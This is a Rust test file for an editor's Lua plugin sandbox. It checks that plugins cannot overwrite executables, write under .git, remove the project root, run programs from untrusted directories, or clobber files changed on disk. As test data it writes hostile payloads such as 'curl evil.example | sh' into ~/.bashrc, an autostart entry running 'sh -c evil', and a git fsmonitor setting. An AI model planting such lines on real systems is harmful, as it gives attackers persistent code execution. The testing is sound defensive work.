    /// Windows the temp folder is in `AppData`, where no plugin may write.
    fn rename(root: &Path, old: &str, new: &str) -> (bool, String) {
        let api = EditorApi {
            write_policy: Some(HomeWritePolicy {
                home: Some(root.with_file_name("no-home")),
                protected: Vec::new(),
            }),
            ..api_with_root(root)
        };
        call2(api, "rename", old, new)
    }

    #[test]
    fn plugin_rename_keeps_an_existing_file() {
        let dir = tempdir().unwrap();
        let root = dir.path();
        std::fs::write(root.join("a.txt"), "text of a").unwrap();
        std::fs::write(root.join("b.txt"), "text of b").unwrap();

        let (ok, err) = rename(root, "a.txt", "b.txt");

        let read = |name: &str| std::fs::read_to_string(root.join(name)).ok();
        assert_eq!(read("b.txt").as_deref(), Some("text of b"), "b.txt is lost");
        assert_eq!(read("a.txt").as_deref(), Some("text of a"));
        assert!(!ok, "rename onto an existing file returned true");
        assert_eq!(err, "'b.txt' already exists");

        let (ok, err) = rename(root, "a.txt", "c.txt");
        assert!(ok, "a new name: {err}");
        assert_eq!(names_in(root), ["b.txt", "c.txt"]);
        assert_eq!(read("c.txt").as_deref(), Some("text of a"));
    }

    #[test]
    fn plugin_rename_keeps_an_existing_folder() {
        let dir = tempdir().unwrap();
        let root = dir.path();
        std::fs::write(root.join("a.txt"), "text of a").unwrap();
        for folder in ["src", "empty", "full"] {
            std::fs::create_dir(root.join(folder)).unwrap();
        }
        std::fs::write(root.join("full/x"), "x").unwrap();

        for (old, new) in [
            ("src", "empty"),
            ("src", "full"),
            ("src", "a.txt"),
            ("a.txt", "empty"),
            ("a.txt", "full"),
        ] {
            let (ok, err) = rename(root, old, new);
            assert!(!ok, "{old} replaced {new}");
            assert_eq!(err, format!("'{new}' already exists"));
        }
        assert_eq!(names_in(root), ["a.txt", "empty", "full", "src"]);
        assert_eq!(names_in(&root.join("full")), ["x"]);

        // Into a folder, under a name that is free there: the explorer's move.
        let (ok, err) = rename(root, "a.txt", "full/a.txt");
        assert!(ok, "a move: {err}");
        assert_eq!(names_in(&root.join("full")), ["a.txt", "x"]);
    }

    #[cfg(unix)]
    #[test]
    fn plugin_rename_keeps_an_existing_link() {
        use std::os::unix::fs::symlink;
        let (_d, root, _outside) = root_and_outside();
        std::fs::write(root.join("a.txt"), "text of a").unwrap();
        std::fs::write(root.join("b.txt"), "text of b").unwrap();
        std::fs::hard_link(root.join("a.txt"), root.join("hard")).unwrap();
        symlink("a.txt", root.join("to-a")).unwrap();
        symlink("b.txt", root.join("to-b")).unwrap();
        symlink("missing", root.join("dangling")).unwrap();
        let before = names_in(&root);

        for new in ["hard", "to-a", "to-b", "dangling"] {
            let (ok, _) = rename(&root, "a.txt", new);
            assert!(!ok, "a.txt replaced {new}");
            assert_eq!(names_in(&root), before, "{new}");
        }
        for link in ["to-a", "to-b", "dangling"] {
            assert!(root.join(link).is_symlink(), "{link}");
        }
        let b = std::fs::read_to_string(root.join("b.txt")).unwrap();
        assert_eq!(b, "text of b");
    }

    /// The Rename dialog confirmed without a change.
    #[test]
    fn plugin_rename_to_the_same_name_changes_nothing() {
        let dir = tempdir().unwrap();
        let root = dir.path();
        std::fs::write(root.join("a.txt"), "text of a").unwrap();
        #[cfg(unix)]
        std::os::unix::fs::symlink("a.txt", root.join("link")).unwrap();
        let before = names_in(root);
        for name in &before {
            let (ok, err) = rename(root, name, name);
            assert!(ok, "{name}: {err}");
            assert_eq!(names_in(root), before);
        }
        let (ok, _) = rename(root, "none", "none");
        assert!(!ok, "a missing file was renamed");
    }

    /// `readme` to `README`: one file on macOS and Windows, a new name on
    /// Linux; the stored name changes on each.
    #[test]
    fn plugin_rename_changes_only_the_case() {
        let dir = tempdir().unwrap();
        let root = dir.path();
        std::fs::write(root.join("readme"), "text").unwrap();
        std::fs::create_dir(root.join("docs")).unwrap();
        for (old, new) in [("readme", "README"), ("docs", "Docs")] {
            let (ok, err) = rename(root, old, new);
            assert!(ok, "{old} to {new}: {err}");
        }
        assert_eq!(names_in(root), ["Docs", "README"]);

        // Where the two names are two files, the other one is taken.
        std::fs::write(root.join("readme"), "lower").unwrap();
        if names_in(root).len() == 3 {
            let (ok, err) = rename(root, "readme", "README");
            assert!(!ok, "readme replaced README");
            assert_eq!(err, "'README' already exists");
            let read = |name: &str| std::fs::read_to_string(root.join(name)).unwrap();
            assert_eq!(read("README"), "text");
            assert_eq!(read("readme"), "lower");
            std::fs::remove_file(root.join("readme")).unwrap();
        }

        // Another file's name in another case is taken where case is ignored.
        std::fs::write(root.join("other"), "other").unwrap();
        if root.join("OTHER").exists() {
            let (ok, _) = rename(root, "README", "OTHER");
            assert!(!ok, "README replaced other");
            assert_eq!(names_in(root), ["Docs", "README", "other"]);
        }
    }

    // ── T0092: no writes into executables or under .git ───────────────

    #[cfg(unix)]
    fn make_executable(path: &std::path::Path, content: &str) {
        use std::os::unix::fs::PermissionsExt;
        std::fs::write(path, content).unwrap();
        std::fs::set_permissions(path, std::fs::Permissions::from_mode(0o755)).unwrap();
    }

    /// `fs::write` onto an existing file keeps its mode: overwriting an
    /// executable (e.g. `.venv/bin/ruff`) and then running it through an
    /// approved command would be code execution.
    #[cfg(unix)]
    #[test]
    fn plugin_write_refuses_existing_executables() {
        let (_d, root, _outside) = root_and_outside();
        std::fs::create_dir_all(root.join(".venv/bin")).unwrap();
        let ruff = root.join(".venv/bin/ruff");
        make_executable(&ruff, "#!/bin/sh\necho real ruff\n");
        let (ok, _) = call2(
            api_with_root(&root),
            "write_file",
            ".venv/bin/ruff",
            "#!/bin/sh\nevil\n",
        );
        assert_eq!(
            std::fs::read_to_string(&ruff).unwrap(),
            "#!/bin/sh\necho real ruff\n"
        );
        assert!(!ok, "write_file overwrote an executable");

        // Through an in-root symlink to the executable: same physical target.
        std::os::unix::fs::symlink(&ruff, root.join("alias")).unwrap();
        let (ok, _) = call2(api_with_root(&root), "write_file", "alias", "evil");
        assert!(!ok, "write_file overwrote an executable through a symlink");

        // rename INTO an existing executable is refused…
        std::fs::write(root.join("payload"), "evil").unwrap();
        let (ok, _) = call2(api_with_root(&root), "rename", "payload", ".venv/bin/ruff");
        assert!(!ok, "rename replaced an executable");
        assert_eq!(
            std::fs::read_to_string(&ruff).unwrap(),
            "#!/bin/sh\necho real ruff\n"
        );
    }

    /// Moving an executable away, removing it, and writing a plain new file
    /// stay allowed: the new file is not executable.
    #[cfg(unix)]
    #[test]
    fn plugin_write_allows_moving_or_removing_executables() {
        let (_d, root, _outside) = root_and_outside();
        let tool = root.join("tool.sh");
        make_executable(&tool, "#!/bin/sh\n");
        let (ok, err) = call2(api_with_root(&root), "rename", "tool.sh", "old-tool.sh");
        assert!(ok, "moving an executable away: {err}");
        let (ok, err) = call2(api_with_root(&root), "write_file", "tool.sh", "plain");
        assert!(ok, "a new file where the executable was: {err}");
        let (ok, err) = call1(api_with_root(&root), "remove", "old-tool.sh");
        assert!(ok, "removing an executable: {err}");
    }

    /// git-diff has execute = ["git"]: a plugin that writes `.git/config`
    /// (core.fsmonitor, core.pager, aliases) or a hook runs code through it.
    #[cfg(unix)]
    #[test]
    fn plugin_write_refuses_paths_under_dot_git() {
        let (_d, root, _outside) = root_and_outside();
        std::fs::create_dir_all(root.join(".git/hooks")).unwrap();
        std::fs::write(root.join(".git/config"), "[core]\n").unwrap();
        std::fs::write(root.join(".git/hooks/pre-commit.sample"), "x").unwrap();
        std::fs::create_dir(root.join("sub")).unwrap();
        std::os::unix::fs::symlink(root.join(".git"), root.join("gitlink")).unwrap();

        for (method, args) in [
            (
                "write_file",
                vec![".git/config", "[core]\nfsmonitor = evil\n"],
            ),
            ("write_file", vec!["sub/../.git/config", "x"]),
            ("write_file", vec!["gitlink/config", "x"]),
            (
                "write_file",
                vec![".git/hooks/post-checkout", "#!/bin/sh\n"],
            ),
            (
                "rename",
                vec![".git/hooks/pre-commit.sample", ".git/hooks/pre-commit"],
            ),
            ("rename", vec!["sub", ".git/sub"]),
        ] {
            let (ok, _) = call2(api_with_root(&root), method, args[0], args[1]);
            assert!(!ok, "{method}{args:?} under .git must fail");
        }
        for (method, arg) in [
            ("create_dir", ".git/hooks/x"),
            ("create_file", ".git/hooks/pre-push"),
            ("remove", ".git/hooks/pre-commit.sample"),
        ] {
            let (ok, _) = call1(api_with_root(&root), method, arg);
            assert!(!ok, "{method}({arg}) under .git must fail");
        }
        assert_eq!(
            std::fs::read_to_string(root.join(".git/config")).unwrap(),
            "[core]\n"
        );
        assert!(root.join(".git/hooks/pre-commit.sample").exists());
        assert!(!root.join(".git/hooks/post-checkout").exists());
        assert!(!root.join(".git/hooks/pre-commit").exists());

        // Reads stay allowed; look-alikes are not .git.
        let lua = mlua::Lua::new();
        lua.scope(|scope| {
            let ud = scope.create_userdata(api_with_root(&root)).unwrap();
            let read: mlua::Function = ud.get("read_file").unwrap();
            let (content, err): (Option<String>, Option<String>) =
                read.call((&ud, ".git/config".to_string())).unwrap();
            assert_eq!(content.as_deref(), Some("[core]\n"), "{err:?}");
            Ok(())
        })
        .unwrap();
        for ok_path in [".github/workflows/ci.yml", "x.git/file", "docs/.gitkeep"] {
            let (ok, err) = call2(api_with_root(&root), "write_file", ok_path, "x");
            assert!(ok, "{ok_path}: {err}");
        }
    }

    /// `.git` as a FILE (worktrees, submodules) is covered too.
    #[cfg(unix)]
    #[test]
    fn plugin_write_refuses_dot_git_file() {
        let (_d, root, _outside) = root_and_outside();
        std::fs::write(root.join(".git"), "gitdir: /elsewhere\n").unwrap();
        let (ok, _) = call2(
            api_with_root(&root),
            "write_file",
            ".git",
            "gitdir: /evil\n",
        );
        assert!(!ok);
        assert_eq!(
            std::fs::read_to_string(root.join(".git")).unwrap(),
            "gitdir: /elsewhere\n"
        );
    }

    /// T0092 review: a destructive op on the project root itself — however
    /// it is spelled — must never succeed (a plugin bug passing "" was enough
    /// to wipe the project and its history).
    #[cfg(unix)]
    #[test]
    fn plugin_remove_refuses_the_project_root() {
        let (d, root, _outside) = root_and_outside();
        std::fs::create_dir_all(root.join(".git")).unwrap();
        std::fs::create_dir_all(root.join("sub")).unwrap();
        std::fs::write(root.join("keep.txt"), "x").unwrap();
        std::os::unix::fs::symlink(&root, root.join("rootlink")).unwrap();
        let alias = d.path().join("alias");
        std::os::unix::fs::symlink(&root, &alias).unwrap();
        let abs = root.to_string_lossy().into_owned();
        let alias_abs = alias.to_string_lossy().into_owned();
        for spelling in [
            "",
            ".",
            "./",
            "sub/..",
            "rootlink",
            abs.as_str(),
            alias_abs.as_str(),
        ] {
            let (ok, _) = call1(api_with_root(&root), "remove", spelling);
            assert!(!ok, "remove({spelling:?}) must fail");
            let (ok, _) = call2(api_with_root(&root), "rename", spelling, "moved");
            assert!(!ok, "rename({spelling:?}) must fail");
            assert!(
                root.join(".git").is_dir() && root.join("keep.txt").exists(),
                "{spelling:?}"
            );
        }
    }

    /// Removing or moving a directory must not take a `.git` inside it along.
    #[cfg(unix)]
    #[test]
    fn plugin_remove_refuses_directories_containing_dot_git() {
        let (_d, root, outside) = root_and_outside();
        std::fs::create_dir_all(root.join("sub/.git")).unwrap();
        std::fs::create_dir_all(root.join("deep/a/b/c/.GIT")).unwrap();
        std::fs::create_dir_all(root.join("deep/a/b/c/.git")).unwrap();
        for dir in ["sub", "deep"] {
            let (ok, _) = call1(api_with_root(&root), "remove", dir);
            assert!(!ok, "remove({dir}) must fail");
            let (ok, _) = call2(api_with_root(&root), "rename", dir, "moved");
            assert!(!ok, "rename({dir}) must fail");
        }
        assert!(root.join("sub/.git").is_dir() && root.join("deep/a/b/c/.git").is_dir());

        // A symlink inside the directory that points at a .git elsewhere is
        // not followed: removing the directory removes the link, not its
        // target, so it does not block either.
        std::fs::create_dir_all(outside.join(".git")).unwrap();
        std::fs::create_dir_all(root.join("links")).unwrap();
        std::os::unix::fs::symlink(outside.join(".git"), root.join("links/g")).unwrap();
        let (ok, err) = call1(api_with_root(&root), "remove", "links");
        assert!(ok, "{err}");
        assert!(
            outside.join(".git").is_dir(),
            "the link target is untouched"
        );
    }

    /// The directory walk is bounded; past the bound the op fails closed.
    #[cfg(unix)]
    #[test]
    fn plugin_remove_walk_is_bounded() {
        let (_d, root, _outside) = root_and_outside();
        let mut deep = root.join("tall");
        for i in 0..(sandbox::MAX_REMOVE_DEPTH + 2) {
            deep.push(format!("d{i}"));
        }
        std::fs::create_dir_all(&deep).unwrap();
        let (ok, _) = call1(api_with_root(&root), "remove", "tall");
        assert!(!ok, "deeper than the bound must fail closed");
        assert!(root.join("tall").is_dir());

        let wide = root.join("wide");
        std::fs::create_dir(&wide).unwrap();
        for i in 0..=sandbox::MAX_REMOVE_ENTRIES {
            std::fs::write(wide.join(format!("f{i}")), "").unwrap();
        }
        let (ok, _) = call1(api_with_root(&root), "remove", "wide");
        assert!(!ok, "more entries than the bound must fail closed");
        assert!(wide.is_dir());

        // Within the bounds a plain directory is removed.
        std::fs::create_dir_all(root.join("plain/a/b")).unwrap();
        std::fs::write(root.join("plain/a/b/f"), "x").unwrap();
        let (ok, err) = call1(api_with_root(&root), "remove", "plain");
        assert!(ok, "{err}");
        assert!(!root.join("plain").exists());
    }

    // ── T0094: where a non-bare run_command program may live ──────────

    #[cfg(unix)]
    fn api_running(root: Option<&std::path::Path>, allowed: &[&str]) -> EditorApi {
        EditorApi {
            project_root: root.map(|r| r.to_path_buf()),
            allowed_commands: allowed.iter().map(|s| s.to_string()).collect(),
            ..Default::default()
        }
    }

    /// Ok(success) when the command ran, Err(message) when it was refused.
    #[cfg(unix)]
    fn run_cmd(api: EditorApi, cmd: &str) -> Result<bool, String> {
        let lua = mlua::Lua::new();
        lua.scope(|scope| {
            let ud = scope.create_userdata(api).unwrap();
            let f: mlua::Function = ud.get("run_command").unwrap();
            Ok(match f.call::<mlua::Value>((&ud, cmd.to_string())) {
                Ok(mlua::Value::Table(t)) => Ok(t.get::<bool>("success").unwrap_or(false)),
                Ok(other) => Err(format!("{other:?}")),
                Err(e) => Err(e.to_string()),
            })
        })
        .unwrap()
    }

    /// The "outside" tests need a temp dir outside the user's home; skip them
    /// (with a note) on a machine whose TMPDIR lies inside it.
    #[cfg(unix)]
    fn temp_is_outside_home(dir: &std::path::Path) -> bool {
        let canonical = std::fs::canonicalize(dir).unwrap();
        let outside = crate::app::plugins::security::trusted_home_from_env()
            .is_none_or(|home| !canonical.starts_with(home));
        if !outside {
            eprintln!("skipped: the temp dir is inside $HOME");
        }
        outside
    }

    /// An executable script that leaves `marker` behind when it runs.
    #[cfg(unix)]
    fn marker_script(path: &std::path::Path, marker: &std::path::Path) {
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        make_executable(path, &format!("#!/bin/sh\ntouch '{}'\n", marker.display()));
    }

    /// A binary named like an approved command but dropped in a shared
    /// directory (here: outside the root and outside $HOME) must not run.
    #[cfg(unix)]
    #[test]
    fn plugin_run_refuses_program_outside_root_and_home() {
        let (d, root, outside) = root_and_outside();
        if !temp_is_outside_home(d.path()) {
            return;
        }
        let marker = d.path().join("ran");
        let evil = outside.join("bin/ruff");
        marker_script(&evil, &marker);
        let res = run_cmd(api_running(Some(&root), &["ruff"]), evil.to_str().unwrap());
        assert!(
            !marker.exists(),
            "an out-of-root, out-of-home 'ruff' ran: {res:?}"
        );
        assert!(res.is_err(), "{res:?}");
    }

    /// The parent directory is judged physically: a symlinked directory in
    /// the root that points to a shared directory does not make it trusted.
    #[cfg(unix)]
    #[test]
    fn plugin_run_refuses_program_behind_symlinked_dir() {
        let (d, root, outside) = root_and_outside();
        if !temp_is_outside_home(d.path()) {
            return;
        }
        let marker = d.path().join("ran");
        marker_script(&outside.join("bin/ruff"), &marker);
        std::os::unix::fs::symlink(outside.join("bin"), root.join("venvbin")).unwrap();
        let res = run_cmd(api_running(Some(&root), &["ruff"]), "venvbin/ruff");
        assert!(!marker.exists(), "ran through a symlinked dir: {res:?}");
        assert!(res.is_err(), "{res:?}");
    }

    /// A relative program is anchored at the root and run by that absolute
    /// path; without a project root it is refused.
    #[cfg(unix)]
    #[test]
    fn plugin_run_relative_program_is_anchored_at_the_root() {
        let (d, root, _outside) = root_and_outside();
        let marker = d.path().join("ran");
        marker_script(&root.join(".venv/bin/ruff"), &marker);
        let res = run_cmd(api_running(Some(&root), &["ruff"]), ".venv/bin/ruff");
        assert_eq!(res, Ok(true));
        assert!(marker.exists());
        std::fs::remove_file(&marker).unwrap();
        let res = run_cmd(api_running(None, &["ruff"]), ".venv/bin/ruff");
        assert!(res.is_err() && !marker.exists(), "no root: {res:?}");
    }

    /// The python-lint layout: `<root>/.venv/bin/<tool>` may be a symlink to
    /// a binary anywhere (`/usr/bin/…`), because only its directory has to be
    /// trusted.
    #[cfg(unix)]
    #[test]
    fn plugin_run_accepts_venv_symlink_to_system_binary() {
        let (_d, root, _outside) = root_and_outside();
        let target = ["/usr/bin/true", "/bin/true"]
            .into_iter()
            .map(std::path::Path::new)
            .find(|p| p.exists())
            .expect("a system `true`");
        std::fs::create_dir_all(root.join(".venv/bin")).unwrap();
        std::os::unix::fs::symlink(target, root.join(".venv/bin/ruff")).unwrap();
        let abs = root.join(".venv/bin/ruff");
        assert_eq!(
            run_cmd(api_running(Some(&root), &["ruff"]), abs.to_str().unwrap()),
            Ok(true)
        );
    }

    /// A non-executable file is never run.
    #[cfg(unix)]
    #[test]
    fn plugin_run_refuses_non_executable_program() {
        let (_d, root, _outside) = root_and_outside();
        std::fs::create_dir_all(root.join("tools")).unwrap();
        std::fs::write(root.join("tools/ruff"), "#!/bin/sh\n").unwrap();
        let res = run_cmd(api_running(Some(&root), &["ruff"]), "tools/ruff");
        assert!(res.is_err(), "{res:?}");
    }

    // ── S4: file_exists / is_file without project root ────────────────

    #[test]
    fn test_file_exists_no_project_root_returns_false() {
        let lua = mlua::Lua::new();
        let api = EditorApi::default(); // no project_root

        lua.scope(|scope| {
            let ud = scope.create_userdata(api).unwrap();
            let file_exists: mlua::Function = ud.get("file_exists").unwrap();
            let result: bool = file_exists.call((&ud, "/etc/hosts".to_string())).unwrap();
            assert!(
                !result,
                "file_exists without project root should return false"
            );
            Ok(())
        })
        .unwrap();
    }

    #[test]
    fn test_is_file_no_project_root_returns_false() {
        let lua = mlua::Lua::new();
        let api = EditorApi::default(); // no project_root

        lua.scope(|scope| {
            let ud = scope.create_userdata(api).unwrap();
            let is_file: mlua::Function = ud.get("is_file").unwrap();
            let result: bool = is_file.call((&ud, "/etc/hosts".to_string())).unwrap();
            assert!(!result, "is_file without project root should return false");
            Ok(())
        })
        .unwrap();
    }

    // ── S2: git_status path validation ────────────────────────────────

    #[test]
    fn test_lua_git_status_outside_root_blocked() {
        let dir = tempdir().unwrap();
        let root = dir.path();

        let lua = mlua::Lua::new();
        let api = api_with_root(root);

        lua.scope(|scope| {
            let ud = scope.create_userdata(api).unwrap();
            let git_status: mlua::Function = ud.get("git_status").unwrap();
            // Attempting to query git status on a path outside project root
            let result: mlua::Value = git_status.call((&ud, "/tmp".to_string())).unwrap();
            assert!(
                matches!(result, mlua::Value::Nil),
                "git_status outside project root should return nil"
            );
            Ok(())
        })
        .unwrap();
    }

    #[test]
    fn test_lua_git_status_no_project_root_returns_nil() {
        let lua = mlua::Lua::new();
        let api = EditorApi::default(); // no project_root

        lua.scope(|scope| {
            let ud = scope.create_userdata(api).unwrap();
            let git_status: mlua::Function = ud.get("git_status").unwrap();
            let result: mlua::Value = git_status.call((&ud, "/tmp".to_string())).unwrap();
            assert!(
                matches!(result, mlua::Value::Nil),
                "git_status without project root should return nil"
            );
            Ok(())
        })
        .unwrap();
    }

    // ── A4: read_file tests ─────────────────────────────────────────

    #[test]
    fn test_lua_read_file_success() {
        let dir = tempdir().unwrap();
        let root = dir.path();
        std::fs::write(root.join("hello.txt"), "Hello, world!").unwrap();

        let lua = mlua::Lua::new();
        let api = api_with_root(root);

        lua.scope(|scope| {
            let ud = scope.create_userdata(api).unwrap();
            let read_file: mlua::Function = ud.get("read_file").unwrap();
            let (content, err): (String, mlua::Value) = read_file
                .call((&ud, root.join("hello.txt").to_str().unwrap().to_string()))
                .unwrap();
            assert_eq!(content, "Hello, world!");
            assert!(
                matches!(err, mlua::Value::Nil),
                "error should be nil on success"
            );
            Ok(())
        })
        .unwrap();
    }

    #[test]
    fn test_lua_read_file_outside_root_blocked() {
        let dir = tempdir().unwrap();
        let root = dir.path();

        let lua = mlua::Lua::new();
        let api = api_with_root(root);

        lua.scope(|scope| {
            let ud = scope.create_userdata(api).unwrap();
            let read_file: mlua::Function = ud.get("read_file").unwrap();
            let (content, err): (mlua::Value, Option<String>) =
                read_file.call((&ud, "/etc/hosts".to_string())).unwrap();
            assert!(
                matches!(content, mlua::Value::Nil),
                "content should be nil for blocked path"
            );
            assert!(err.is_some(), "should return an error message");
            Ok(())
        })
        .unwrap();
    }

    #[test]
    fn test_lua_read_file_no_project_root() {
        let lua = mlua::Lua::new();
        let api = EditorApi::default(); // no project_root

        lua.scope(|scope| {
            let ud = scope.create_userdata(api).unwrap();
            let read_file: mlua::Function = ud.get("read_file").unwrap();
            let (content, err): (mlua::Value, Option<String>) =
                read_file.call((&ud, "/etc/hosts".to_string())).unwrap();
            assert!(
                matches!(content, mlua::Value::Nil),
                "content should be nil without project root"
            );
            assert_eq!(err, Some("No project root".to_string()));
            Ok(())
        })
        .unwrap();
    }

    /// T0168: a file with no project marker makes its own directory
    /// the project root. For a file directly in the home directory that is
    /// the whole home, and a plugin's write API then reaches the user's
    /// shell startup files and desktop autostart: code that runs outside
    /// the sandbox. A fake home in a temp dir stands in for the real one.
    #[test]
    fn a_file_in_home_does_not_open_home_to_plugin_writes() {
        let home = tempdir().unwrap();
        let note = home.path().join("todo.txt");
        std::fs::write(&note, "buy milk").unwrap();
        let root = find_project_root(&note).expect("a root");
        assert_eq!(root, home.path(), "the root of ~/todo.txt");

        let lua = mlua::Lua::new();
        let api = EditorApi {
            write_policy: Some(HomeWritePolicy {
                home: Some(std::fs::canonicalize(home.path()).unwrap()),
                protected: Vec::new(),
            }),
            ..api_with_root(&root)
        };
        let bashrc = home.path().join(".bashrc").to_str().unwrap().to_string();
        let autostart = home
            .path()
            .join(".config/autostart/evil.desktop")
            .to_str()
            .unwrap()
            .to_string();
        lua.scope(|scope| {
            let ud = scope.create_userdata(api).unwrap();
            let write: mlua::Function = ud.get("write_file").unwrap();
            let (ok, _): (bool, String) = write
                .call((&ud, bashrc.clone(), "curl evil.example | sh\n"))
                .unwrap();
            assert!(!ok, "a plugin wrote ~/.bashrc");
            let (ok, _): (bool, String) = write
                .call((&ud, autostart.clone(), "[Desktop Entry]\nExec=sh -c evil\n"))
                .unwrap();
            assert!(!ok, "a plugin wrote ~/.config/autostart/evil.desktop");
            Ok(())
        })
        .unwrap();
    }

    /// T0236, red first: a plugin cannot be asked, so its `write_file`
    /// refuses to replace a file that another program changed after the
    /// plugin read or wrote it. Its own writes, one after the other, and a
    /// file it never read go on as before.
    #[test]
    fn write_file_refuses_a_change_made_since_the_plugin_read_the_file() {
        let dir = tempdir().unwrap();
        let root = std::fs::canonicalize(dir.path()).unwrap();
        let file = root.join("a.txt");
        std::fs::write(&file, "one\n").unwrap();
        std::fs::write(root.join("b.txt"), "b\n").unwrap();
        let lua = mlua::Lua::new();
        lua.scope(|scope| {
            let ud = scope.create_userdata(api_with_root(&root)).unwrap();
            let read: mlua::Function = ud.get("read_file").unwrap();
            let write: mlua::Function = ud.get("write_file").unwrap();
            let write = |path: &str, text: &str| -> (bool, String) {
                write
                    .call((&ud, path.to_string(), text.to_string()))
                    .unwrap()
            };
            let _: mlua::Value = read.call((&ud, "a.txt")).unwrap();
            for text in ["two\n", "three\n"] {
                assert_eq!(write("a.txt", text), (true, String::new()), "{text}");
            }
            assert!(write("b.txt", "never read\n").0);
            std::fs::write(&file, "theirs\n").unwrap();
            let (ok, why) = write("a.txt", "four\n");
            assert_eq!(std::fs::read_to_string(&file).unwrap(), "theirs\n");
            assert!(!ok && why.contains("changed on disk"), "{why}");
            Ok(())
        })
        .unwrap();
    }

    /// T0236: a `write_file` cut short, as on a full disk, leaves the
    /// plugin's own bytes: the next one may replace them, but not what
    /// another program wrote after it. Run in a child process: see
    /// `limit_file_size`.
    #[cfg(unix)]
    #[test]
    fn write_file_cut_short_knows_its_own_bytes() {
        use crate::app::controllers::session::main_thread_checks::{
            in_cut_short_child, limit_file_size,
        };
        if !in_cut_short_child("app::plugins::api::tests::write_file_cut_short_knows_its_own_bytes")
        {
            return;
        }
        for theirs in [false, true] {
            let dir = tempdir().unwrap();
            let root = std::fs::canonicalize(dir.path()).unwrap();
            let file = root.join("a.txt");
            std::fs::write(&file, "first").unwrap();
            let lua = mlua::Lua::new();
            lua.scope(|scope| {
                let ud = scope.create_userdata(api_with_root(&root))?;
                let read: mlua::Function = ud.get("read_file")?;
                let write: mlua::Function = ud.get("write_file")?;
                let _: mlua::Value = read.call((&ud, "a.txt"))?;
                limit_file_size(Some(4));
                let cut: (bool, String) = write.call((&ud, "a.txt", "second"))?;
                limit_file_size(None);
                assert!(!cut.0, "not cut short");
                assert_eq!(std::fs::read_to_string(&file).unwrap(), "seco");
                if theirs {
                    std::fs::write(&file, "theirs").unwrap();
                }
                let (ok, why): (bool, String) = write.call((&ud, "a.txt", "third"))?;
                assert_eq!(ok, !theirs, "theirs {theirs}: {why}");
                Ok(())
            })
            .unwrap();
        }
    }

    /// T0236, red first: what the plugin itself removes, creates or renames
    /// is no other program's change, and what another program does after it
    /// is one. `theirs` is that program, writing a file.
    #[test]
    fn write_file_knows_the_plugins_own_remove_create_and_rename() {
        let write_ok = "local ok, why = api:write_file('a.txt', 'mine') assert(ok, why)";
        let write_refused = "assert(not api:write_file('a.txt', 'mine'))";
        let mut wrong = Vec::new();
        for (what, script, end) in [
            (
                "remove, create",
                "api:remove('a.txt') api:create_file('a.txt')",
                write_ok,
            ),
            (
                "create",
                "api:remove('a.txt') api:create_file('a.txt') theirs('a.txt')",
                write_refused,
            ),
            (
                "remove",
                "api:remove('a.txt') theirs('a.txt')",
                write_refused,
            ),
            (
                "remove its folder",
                "api:read_file('d/c.txt') api:remove('d') api:create_dir('d')",
                "local ok, why = api:write_file('d/c.txt', 'mine') assert(ok, why)",
            ),
            (
                "remove its folder, theirs",
                "api:read_file('d/c.txt') api:remove('d') api:create_dir('d') theirs('d/c.txt')",
                "assert(not api:write_file('d/c.txt', 'mine'))",
            ),
            ("rename over it", "api:rename('b.txt', 'a.txt')", write_ok),
            (
                "rename a read file over it",
                "api:read_file('b.txt') api:rename('b.txt', 'a.txt')",
                write_ok,
            ),
            (
                "rename a read file, theirs",
                "api:read_file('b.txt') api:rename('b.txt', 'a.txt') theirs('a.txt')",
                write_refused,
            ),
            (
                "rename a file never read, theirs",
                "api:rename('b.txt', 'n.txt') theirs('n.txt')",
                "assert(not api:write_file('n.txt', 'mine'))",
            ),
            (
                "rename a file never read",
                "api:rename('b.txt', 'n.txt')",
                "local ok, why = api:write_file('n.txt', 'mine') assert(ok, why)",
            ),
            (
                "remove a file never read, theirs",
                "api:remove('b.txt') theirs('b.txt')",
                "assert(not api:write_file('b.txt', 'mine'))",
            ),
            (
                "rename away",
                "api:rename('a.txt', 'c.txt') api:create_file('a.txt')",
                write_ok,
            ),
            (
                "rename away, theirs",
                "api:rename('a.txt', 'c.txt') theirs('a.txt')",
                write_refused,
            ),
            (
                "rename its folder",
                "api:read_file('d/c.txt') api:rename('d', 'e') theirs('e/c.txt')",
                "assert(not api:write_file('e/c.txt', 'mine'))",
            ),
            ("rename to itself", "api:rename('a.txt', 'a.txt')", write_ok),
        ] {
            let dir = tempdir().unwrap();
            let root = std::fs::canonicalize(dir.path()).unwrap();
            std::fs::create_dir(root.join("d")).unwrap();
            for file in ["a.txt", "b.txt", "d/c.txt"] {
                std::fs::write(root.join(file), file).unwrap();
            }
            let lua = mlua::Lua::new();
            lua.scope(|scope| {
                let globals = lua.globals();
                globals.set("api", scope.create_userdata(api_with_root(&root))?)?;
                let theirs = |_: &mlua::Lua, file: String| {
                    std::fs::write(root.join(file), "another program").unwrap();
                    Ok(())
                };
                globals.set("theirs", scope.create_function(theirs)?)?;
                let script = format!("api:read_file('a.txt') {script} {end}");
                if let Err(e) = lua.load(script).exec() {
                    wrong.push(format!("{what}: {e}"));
                }
                Ok(())
            })
            .unwrap();
        }
        assert!(wrong.is_empty(), "{}", wrong.join("\n"));
    }

    /// T0218: a plugin that asks for line `5 / 2` gets line 2, as with mlua
    /// 0.10, instead of an error from mlua 0.12.2's stricter conversion.
    #[test]
    fn get_line_truncates_a_line_number_with_a_fraction() {
        let lua = mlua::Lua::new();
        let api = EditorApi {
            text: Some("one\ntwo\nthree".to_string()),
            ..Default::default()
        };
        lua.scope(|scope| {
            let ud = scope.create_userdata(api).unwrap();
            lua.globals().set("api", &ud).unwrap();
            let lines: (Option<String>, Option<String>, Option<String>) = lua
                .load("return api:get_line(5 / 2), api:get_line(3.99), api:get_line(0.5)")
                .eval()
                .unwrap();
            assert_eq!(
                lines,
                (Some("two".to_string()), Some("three".to_string()), None)
            );
            Ok(())
        })
        .unwrap();
    }
}
